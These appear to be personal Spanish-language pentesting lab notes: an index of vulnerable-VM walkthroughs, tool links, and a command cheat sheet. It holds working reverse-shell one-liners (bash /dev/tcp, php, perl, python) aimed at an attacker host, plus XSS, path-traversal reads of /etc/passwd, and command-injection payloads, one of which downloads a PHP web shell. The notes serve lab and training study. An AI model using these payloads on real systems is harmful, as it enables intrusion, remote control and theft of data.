# WALKTHROUGHS

En este apartado se detallara el procedimiento aplicado para realizar el pentesting en cada VM:
* [[VM Lampiao - Drupal 32 bits]]
* [[VM Toppo - 32 bits]]
* [[Basic pentesting 1]]
* [[Basic pentesting 2]]
* [[Blacklight]]
* [[Derpstink]]
* [[typhoon]]
* [[diana]]
* [[lazysysadmin]]
* [[Quaoar]]
* [[covfefe]]
* [[fowsniff]]
* [[Droopy]]
* [[vancouver]]
* [[SecTalks: BNE0x03 - Simple]]
* [[Fristileaks]]
* [[lin.security1]]
* [[bulldog]]
* [[mr.robot]]
* [[raven]]
* [[stapler]]
* [[overthewire -> Bandit ]]
* [[DC-1]]
* [[HackinIos]]
* [[Web Developer: 1]]
* [[Docker notsosecure.com]]
* [[replay]]
* [[eric-GitTools]]
* [[happycorp - john]]
* [[sputnik - splunk]]
* [[silky - export]]

# Utilidades

* [ tips and tricks ](https://jivoi.github.io/2015/07/01/pentest-tips-and-tricks/)
* [Crear wordlists de passwords](https://github.com/Mebus/cupp)
* [RapidScan - remote - The Multi-Tool Web Vulnerability Scanner](https://github.com/skavngr/rapidscan)
* [kernelpop - local](https://github.com/spencerdodd/kernelpop)
* [Lynis - local - audit system UNIX](https://cisofy.com/lynis/)
* [unixs-privs-check - local](http://pentestmonkey.net/tools/audit/unix-privesc-check)
* [exploit binaries unix - local](https://gtfobins.github.io/)

## [[ NMAP ]]

## [Network Vuln](https://github.com/threat9/routersploit)

## snmpcheck

Muestras la información obtenida por SNMP de forma amigable

`snmpcheck -t x.x.x.x`

## msfconsole

Primero tendremos que iniciar la BBD postgresql:

`/etc/init.d/postgresql start`

Ahora ya podemos entrar dentro de la consola:

`msfconsole`

Para buscar y utilizar un exploit:

`search TEST`

`exploit TEST`

Si queremos saber que variables podemos utilizar en el exploit:

`info`

`SET RHOST x.x.x.x`

[[reverse msfconsole]]

## theharvester

Obtener información de un dominio desde diferentes motores de búsqueda:

`theharvester -d test.com -l 200 -b google`

## DNSenum

Mostrar toda la información posible de un dominio:

`dnsenum --enum test.com`

## Bruteforce Web directorios

Vulnerabilidades web

` nikto  -C all -host x.x.x.x`

* [OSmedeus - remote - Scan/dir/vuln](https://securityonline.info/osmedeus/)

## Wordpress scanner

` wpscan --url http://IP/ --enumerate p`
` wpscan --enumerate u --disable-tls-checks --url https://IP:12380/blogblog`

## Binarios SUID

Buscar archivos con SUID configurado:

`find / -perm -u=s -type f 2>/dev/null`

## Reverse shell

Maquina atacante:

` nc -vlp 8080`

Maquina victima

	php -r '$sock=fsockopen("attackerip",8080);exec("/bin/sh -i <&3 >&3 2>&3");'`
	bash -i >& /dev/tcp/attackerip/8080 0>&1`
	perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"attackerip:443");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
        perl -e 'use Socket;$i="172.31.255.142";$p=8085;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
    python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("attackerIP",8080));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

* [php-reverse-shell](http://pentestmonkey.net/tools/web-shells/php-reverse-shell)

Una vez obtenida la shell:

	python -c 'import pty;pty.spawn("/bin/bash")'
        <Ctrl+z> bg
        stty raw -echo
        fg
        reset

# Web for pentester

Pruebas extraídas de la web: https://pentesterlab.com/exercises/web_for_pentester

## XSS

      http://172.31.255.111/xss/example1.php?name=%3Cscript%3Ealert(%22HACKER%22)%3C/script%3E
## File include
       
     http://172.31.255.111/fileincl/example1.php?page=../../../../etc/passwd
     http://172.31.255.111/fileincl/example1.php?page=../../../../etc/passwd%00
     http://xqi.cc/index.php?m=php://filter/convert.base64-encode/resource=index


## Command exec

    http://172.31.255.111/commandexec/example1.php?ip=127.0.0.1|cat /etc/passwd
    http://172.31.255.111/commandexec/example1.php?ip=127.0.0.1|wget –no-check-certificate https://raw.githubusercontent.com/flozz/p0wny-shell/master/shell.php
    http://172.31.255.111/commandexec/example2.php?ip=8.8.8.8%0aid

